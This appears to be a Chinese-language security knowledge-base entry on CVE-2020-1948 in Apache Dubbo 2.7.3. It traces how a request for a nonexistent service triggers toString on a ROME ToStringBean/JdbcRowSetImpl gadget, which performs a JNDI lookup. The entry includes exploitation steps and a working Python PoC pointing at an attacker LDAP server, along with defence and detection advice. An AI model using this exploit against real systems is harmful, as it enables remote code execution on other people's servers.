---
id: web-java-deser-hessian-dubbo-getinvoker-exception-arg-tostring-rce
title: Dubbo <=2.7.4 服务不存在异常信息拼接 inv 触发后反序列化 toString RCE：RpcInvocation.toString→ToStringBean→JdbcRowSetImpl JNDI
type: scenario
domain: web
path: web/java/deserialization/hessian
technique: dubbo-getinvoker-exception-inv-tostring-post-deserialization
tags:
- java
- dubbo
- hessian
- hessian2
- deserialization
- post-deserialization
- tostring
- rpc
- jndi
- rome
- jdbcrowsetimpl
- rce
cve:
- CVE-2020-1948
severity: critical
confidence: high
affected_versions: 2.7.3（原文演示直接拼接 inv 的版本；原文称 2.7.5+ 改用 getInvocationWithoutData 清空参数）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1002
  verified_at: '2026-11-22T02:04:14+08:00'
  notes: 已对照原文核对：2.7.3 getInvoker 异常消息拼接 inv 经 RpcInvocation.toString→ToStringBean→JdbcRowSetImpl JNDI，调用栈与 dubbo-py PoC、截图 02/03 一致；affected_versions 按原文 2.7.3/2.7.5 对比保留；标题 <=2.7.4 为原文陈述之推论；未执行 PoC
url: /docs/web/java/deserialization/hessian/web-java-deser-hessian-dubbo-getinvoker-exception-arg-tostring-rce/
draft: false
kb_aliases:
- Dubbo 后反序列化
- Not found exported service toString
- RpcInvocation.toString 触发
- dubbo-py RCE
- Dubbo 2.7.3 反序列化
- ToStringBean JdbcRowSetImpl
---

## 一句话结论

Dubbo provider 在请求的 serviceKey 找不到对应 exporter 时，`DubboProtocol.getInvoker` 抛出的 `RemotingException` 消息里直接字符串拼接了 `inv`；拼接会调用 `RpcInvocation.toString()` 进而对 arguments 逐个 `String.valueOf`，把早已随 Hessian2 解码完成、但反序列化阶段本身不触发 gadget 的 `ToStringBean(JdbcRowSetImpl)` 参数对象带进 `toString()`，经 `JdbcRowSetImpl.getDatabaseMetaData → connect → InitialContext.lookup` 执行 JNDI 远程类加载 RCE。攻击者只需向 Dubbo 端口发送一个「服务名不存在 + 恶意参数对象」的请求，无需目标方法真实存在。

## 原理

- **参数反序列化与 gadget 触发分离**：`DecodeableRpcInvocation.decode` 用 `Hessian2ObjectInput.readObject` 把请求里的 arguments 逐个还原为流中声明的类（`ToStringBean`、`JdbcRowSetImpl` 等只是普通数据对象），这一步不会自动调用 hashCode/toString，因此不依赖 HashMap/TreeMap 入口。
- **服务不存在才进入异常分支**：解码/处理调用参数期间（原文调试栈为 `DecodeableRpcInvocation.decode → CallbackServiceCodec.decodeInvocationArgument → DubboProtocol.getInvoker`），`getInvoker` 按 serviceKey 在 `exporterMap` 中查找 `DubboExporter`；攻击者构造不存在的 `service_name`（或 version/group 不匹配）使 `exporter == null`。
- **异常消息拼接触发 toString**：2.7.3/2.7.4 的代码为 `throw new RemotingException(channel, "Not found exported service: " + serviceKey + " in " + this.exporterMap.keySet() + ... + ", message:" + inv)`。Java 的 `"..." + inv` 编译为 `StringBuilder.append(Object)`，内部 `String.valueOf(inv)` 调用 `RpcInvocation.toString()`；`RpcInvocation.toString()` 会把 arguments 数组展开为 `Arrays.toString(arguments)`，对每个元素再 `String.valueOf`，于是恶意参数的 `toString()` 被调用。
- **Rome ToStringBean 链**：`ToStringBean.toString()` 通过反射遍历 `_obj` 的所有 getter；`_obj` 为 `JdbcRowSetImpl` 且 `dataSource`/`dataSourceName` 为 `ldap://attacker/xxx` 时，`getDatabaseMetaData()` → `connect()` → `InitialContext.lookup(dataSource)`，由攻击者 LDAP/HTTP 服务返回引用并加载恶意类。
- **本质是「后反序列化」**：漏洞点不在反序列化器本身，而在反序列化完成后的业务代码对不可信对象做字符串格式化（日志/异常消息）时才真正引爆 gadget；这也是后续补丁 `getInvocationWithoutData`（非 debug 时把 `RpcInvocation.arguments` 置空）的修复动机。
- **原文验证**：python dubbo-py PoC 在 Dubbo 2.7.3 上成功触发，调试栈为 `DubboCodec.decodeBody → DecodeableRpcInvocation.decode → CallbackServiceCodec.decodeInvocationArgument → DubboProtocol.getInvoker → StringBuilder.append → String.valueOf → RpcInvocation.toString → ToStringBean.toString → JdbcRowSetImpl.getDatabaseMetaData → connect → InitialContext.lookup`。

## 触发条件

- Dubbo provider 版本为直接拼接 `inv` 的旧版本（原文演示 2.7.3；原文称 2.7.5+ 改为 `getInvocationWithoutData`，且 2.7.6+ 另加 `isGenericCall/isEcho` 检查）。
- 攻击者可达 dubbo 协议端口（默认 20880，原文 demo 12345），序列化方式为 hessian2。
- provider classpath 含 Rome（`ToStringBean`）与 JDK 自带 `com.sun.rowset.JdbcRowSetImpl`。
- provider 能出网访问攻击者 LDAP/HTTP 服务，且 JDK 允许远程 codebase（原文环境 JDK 8u191 以下；高版本需换本地 classpath/JNDI 绕过）。
- 请求的 service name（及 version/group）在 provider 上不存在，使 `exporter == null` 进入异常分支；对方法名无真实存在性要求。

## 利用步骤

1. 确认目标 Dubbo provider 端口与 hessian2 编码，准备可访问的 LDAP/HTTP 恶意服务（如 JNDI-Injection-Exploit 或 marshalsec 托管 `Exploit.class`）。
2. 用 dubbo-py 构造参数对象：`JdbcRowSetImpl`（`dataSource=ldap://<attacker>:1389/<key>`）+ `java.lang.Class(name=com.sun.rowset.JdbcRowSetImpl)` + `ToStringBean(beanClass=..., obj=JdbcRowSetImpl)`。
3. `client.send_request_and_return_response(service_name='任意不存在的服务', method_name='任意方法', args=[toStringBean])` 向 provider 发送请求。
4. provider 解码参数后按 serviceKey 查找 exporter 失败，抛异常拼接 `inv` → `RpcInvocation.toString` → `ToStringBean.toString` → `JdbcRowSetImpl.connect` → `InitialContext.lookup`。
5. LDAP 服务返回引用，provider 加载并初始化恶意类（弹计算器/命令执行）；原文截图由 JNDI-Injection-Exploit 弹出计算器。

## PoC

```python
# 原文 python 版本 PoC 整理（未执行；dubbo-py: pip3 install dubbo-py）
from dubbo.codec.hessian2 import Decoder, new_object
from dubbo.client import DubboClient

client = DubboClient('192.168.2.1', 12345)

JdbcRowSetImpl = new_object(
    'com.sun.rowset.JdbcRowSetImpl',
    dataSource="ldap://192.168.2.2:1389/nnyvbt",
    strMatchColumns=["foo"])
JdbcRowSetImplClass = new_object(
    'java.lang.Class', name="com.sun.rowset.JdbcRowSetImpl")
toStringBean = new_object(
    'com.rometools.rome.feed.impl.ToStringBean',
    beanClass=JdbcRowSetImplClass, obj=JdbcRowSetImpl)

# 关键：service_name 不存在，迫使 provider 走 getInvoker 异常消息拼接 inv
resp = client.send_request_and_return_response(
    service_name='any_name', method_name='any_method', args=[toStringBean])
print(resp)
```

## 变体与关联

- 触发出口同为 `RpcInvocation.toString()`：2.7.8 callback 分支在 `logger.warn` 里拼接 inv，是同一「后反序列化」思路在另一条分支的遗漏，见 [[web-java-deser-dubbo-callback-attachment-tostring-provider-rce]]。
- 补丁旁路变体：2.7.5+ 的 `getInvocationWithoutData` 在 debug 日志开启时直接返回原 invocation，异常拼接仍能触发本链，见 [[web-java-deser-hessian-dubbo-getinvocationwithoutdata-debug-bypass]]。
- 同版本另一触发面：Hessian2 反序列化阶段直接经 `MapDeserializer.doReadMap → HashMap.put → EqualsBean.hashCode → ToStringBean.toString` 引爆，见 [[web-java-deser-hessian-dubbo-provider-argument-deserialization-rce]]；该 Java 版 PoC 用正确服务名/方法名使 pts 非空、绕过 2.7.6+ 的 `isGenericCall` 检查，见 [[web-java-deser-hessian-dubbo-pts-emptyclassarray-filter-bypass]]。
- 方法名白名单旁路（`$invoke`/`$invokeAsync`/`$echo`）见 [[web-java-deser-hessian-dubbo-generic-method-name-invoke-bypass]]（CVE-2020-11995）。
- 其它 Hessian2 的 toString 触发原语：[[web-java-deser-hessian2-protocol-error-tostring-trigger]]（协议错误路径 `expect` 拼接）与 [[web-java-deser-hessian-jndi-outbound-chains]]（出网 JNDI 链替换）。
- 边界：provider 升级到用 `getInvocationWithoutData` 清洗的版本且未开 debug 日志时本链失效；JDK 8u191+ 且未配本地绕过时 JNDI 远程 codebase 被阻断；无 Rome 依赖需换其它 toString gadget。

## 检测与防御

- 防御：升级 Dubbo；错误日志/异常消息中禁止直接拼接 `Invocation` 对象，必须先用 `getInvocationWithoutData` 清洗并判断日志级别；对 Dubbo 端口做网络隔离；启用序列化白名单（`serialization.security.check`）；JDK 升级到 8u191+ 并保持 `trustURLCodebase=false`；移除 Rome 等不必要 gadget 依赖。
- 检测：Dubbo 流量中出现 `Not found exported service` 异常且请求携带 `com.rometools.rome.feed.impl.ToStringBean`/`com.sun.rowset.JdbcRowSetImpl`；provider 解码后立即出现 LDAP/RMI 外连；`RpcInvocation.toString` 相关异常栈与 JNDI lookup 日志。
